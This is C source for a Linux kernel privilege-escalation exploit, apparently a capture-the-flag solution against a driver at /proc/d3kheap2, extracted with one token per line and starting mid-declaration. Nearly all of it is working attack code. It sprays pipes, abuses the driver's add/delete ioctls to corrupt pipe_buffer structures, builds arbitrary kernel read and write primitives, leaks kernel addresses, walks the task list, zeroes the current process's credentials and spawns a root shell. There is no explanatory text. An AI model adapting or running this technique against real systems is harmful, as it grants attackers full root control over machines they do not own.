MAX_PIPE 
*
 
2
]
[
2
]
;

int
 parent_index 
=
 
-
1
;

int
 child_index 
=
 
-
1
;

size_t vmemmap_base
;

size_t page_offset_base 
=
 
0xffff800000000000
;

size_t kernel_base 
=
 
0
;

size_t current_task 
=
 
0
;

size_t current_cred 
=
 
0
;

/* Get real address */

#
define
 
REAL
(
addr
)
 
(
kernel_base 
-
 
0xffffffff81000000
 
+
 
(
addr
)
)

struct
 
pipe_buffer
 
{

 
char
 
*
 page
;

 
unsigned
 
int
 offset
;

 
unsigned
 
int
 len
;

 
// No-use

}
;

size_t 
read_word
(
size_t addr
)

{

 
struct
 
pipe_buffer
 l_pipe
;

 size_t result 
=
 
-
1
;

 l_pipe
.
page 
=
 
(
char
*
)
(
vmemmap_base
+
(
(
(
(
addr
)
&
(
~
0xfff
)
)
-
page_offset_base
)
/
0x1000
)
*
0x40
)
;

 l_pipe
.
len 
=
 
0x1000
;

 l_pipe
.
offset 
=
 
(
addr
)
&
(
0xfff
)
;

 
write
(
pipe_fds
[
parent_index
]
[
1
]
,
 
&
l_pipe
,
 
sizeof
(
l_pipe
)
)
;

 
read
(
pipe_fds
[
child_index
]
[
0
]
,
 
&
result
,
 
sizeof
(
result
)
)
;

 
read
(
pipe_fds
[
parent_index
]
[
0
]
,
 
&
l_pipe
,
 
sizeof
(
l_pipe
)
)
;
 
// clear cache

 
return
 result
;

}

size_t 
write_word
(
size_t addr
,
 size_t value
)

{

 
struct
 
pipe_buffer
 l_pipe
;

 l_pipe
.
page 
=
 
(
char
*
)
(
vmemmap_base
+
(
(
(
(
addr
)
&
(
~
0xfff
)
)
-
page_offset_base
)
/
0x1000
)
*
0x40
)
;

 l_pipe
.
len 
=
 
(
addr
)
&
(
0xfff
)
;

 l_pipe
.
offset 
=
 
0
;

 
write
(
pipe_fds
[
parent_index
]
[
1
]
,
 
&
l_pipe
,
 
sizeof
(
l_pipe
)
)
;

 
write
(
pipe_fds
[
child_index
]
[
1
]
,
 
&
value
,
 
sizeof
(
value
)
)
;

 
read
(
pipe_fds
[
parent_index
]
[
0
]
,
 
&
l_pipe
,
 
sizeof
(
l_pipe
)
)
;
 
// clear cache

 
return
 
0
;

}

#
define
 
INIT_TASK
 
0xFFFFFFFF82C0D540

#
define
 
TASK_OFFSET
 
0x478

#
define
 
PID_OFFSET
 
0x548

#
define
 
PTR_CRED_OFFSET
 
0x718

size_t 
get_current_task
(
)

{

 size_t task 
=
 
REAL
(
INIT_TASK
)
;

 size_t result 
=
 
0
;

 
int
 i 
=
 
0
;

 
int
 pid
;

 
int
 current_task_pid 
=
 
getpid
(
)
;

 
while
(
result 
==
 
0
 
&&
 i
++
 
<
 
128
)

 
{

 task 
=
 
read_word
(
task 
+
 TASK_OFFSET 
+
 
8
)
 
-
 TASK_OFFSET
;

 
printf
(
"task: %#lx\n"
,
 task
)
;

 
if
(
task 
==
 INIT_TASK
)

 
{

 
break
;

 
}

 pid 
=
 
read_word
(
task 
+
 PID_OFFSET
)
;

 
printf
(
"pid: %d\n"
,
 pid
)
;

 
if
(
pid 
==
 current_task_pid
)

 
{

 result 
=
 task
;

 
}

 
}

 
return
 result
;

}

int
 
main
(
)

{

 size_t index
;

 
char
 buf
[
0x4000
]
;

 
int
 i
;

 
setbuf
(
stdout
,
 
NULL
)
;

 fd 
=
 
open
(
"/proc/d3kheap2"
,
 O_RDWR
)
;

 
if
(
fd 
==
 
-
1
)

 
{

 
perror
(
"open"
)
;

 
exit
(
EXIT_FAILURE
)
;

 
}

 
for
 
(
i 
=
 
0
;
 i 
<
 MAX_PIPE 
*
 
2
;
 i
++
)

 
{

 
pipe
(
pipe_fds
[
i
]
)
;

 
}

 
for
 
(
i 
=
 
0
;
 i 
<
 
0x100
;
 i
++
)

 
{

 index 
=
 i
;

 
ioctl
(
fd
,
 ADD
,
 
&
index
)
;

 
}

 
for
 
(
i 
=
 
0
;
 i 
<
 
0x100
;
 i
++
)

 
{

 index 
=
 i
;

 
ioctl
(
fd
,
 DEL
,
 
&
index
)
;

 
}

 
 
for
 
(
i 
=
 
0
;
 i 
<
 MAX_PIPE
;
 i
++
)

 
{

 
fcntl
(
pipe_fds
[
i
]
[
1
]
,
 F_SETPIPE_SZ
,
 
0x1000
 
*
 
30
)
;

 
}

 
for
 
(
i 
=
 
0
;
 i 
<
 
0x100
;
 i
++
)

 
{

 index 
=
 i
;

 
ioctl
(
fd
,
 DEL
,
 
&
index
)
;

 
}

 
for
 
(
i 
=
 MAX_PIPE
;
 i 
<
 MAX_PIPE 
*
 
2
;
 i
++
)

 
{

 
memset
(
buf
,
 
0
,
 
0x1000
)
;

 
write
(
pipe_fds
[
i
]
[
1
]
,
 buf
,
 
0x28
)
;

 
}

 
for
 
(
i 
=
 
0
;
 i 
<
 MAX_PIPE
;
 i
++
)

 
{

 
memset
(
buf
,
 
0
,
 
0x1000
)
;

 
write
(
pipe_fds
[
i
]
[
1
]
,
 buf
,
 
0xf00
+
i
)
;

 
}

 
for
 
(
i 
=
 MAX_PIPE
;
 i 
<
 MAX_PIPE 
*
 
2
;
 i
++
)

 
{

 
memset
(
buf
,
 
0
,
 
0x1000
)
;

 
read
(
pipe_fds
[
i
]
[
0
]
,
 buf
,
 
0x28
)
;

 
if
 
(
*
(
size_t
*
)
buf
)

 
{

 parent_index 
=
 i
;

 child_index 
=
 
*
(
int
*
)
(
buf
+
0xc
)
 
&
 
0xff
;

 kernel_base 
=
 
*
(
size_t
*
)
(
buf
+
0x10
)
 
-
 
0x141f9c8
;

 vmemmap_base 
=
 
*
(
size_t
*
)
(
buf
+
0
)
 
&
 
(
~
0xfffffff
)
;

 
printf
(
"parent_index: %d\n"
,
 parent_index
)
;

 
printf
(
"child_index: %d\n"
,
 child_index
)
;

 
printf
(
"kernel_base: 0x%lx\n"
,
 kernel_base
)
;

 
printf
(
"vmemmap_base: 0x%lx\n"
,
 vmemmap_base
)
;

 
break
;

 
}

 
}

 
if
 
(
parent_index 
==
 
-
1
 
||
 child_index 
==
 
-
1
)

 
{

 
printf
(
"Not Found\n"
)
;

 
exit
(
EXIT_FAILURE
)
;

 
}

 
for
 
(
i 
=
 
0
;
 i 
<
 
0x80000
;
 i
++
)

 
{

 
if
 
(
read_word
(
REAL
(
0xffffffff82d3d670
)
)
 
==
 
0x6f6d2f6e6962732f
)

 
{

 
printf
(
"page_offset_base: 0x%lx\n"
,
 page_offset_base
)
;

 
break
;

 
}

 page_offset_base 
+=
 
0x10000000
;

 
}

 
printf
(
"getpid: 0x%x\n"
,
 
getpid
(
)
)
;

 current_task 
=
 
get_current_task
(
)
;

 
printf
(
"current_task: 0x%lx\n"
,
 current_task
)
;

 current_cred 
=
 
read_word
(
current_task 
+
 PTR_CRED_OFFSET
)
;

 
printf
(
"current_cred: 0x%lx\n"
,
 current_cred
)
;

 
for
 
(
i 
=
 
0
;
 i 
<
 
4
;
 i
++
)

 
{

 
write_word
(
current_cred
+
8
+
i
*
8
,
 
0
)
;

 
}

 
system
(
"/bin/sh"
)
;

 
return
 
0
;

}
```
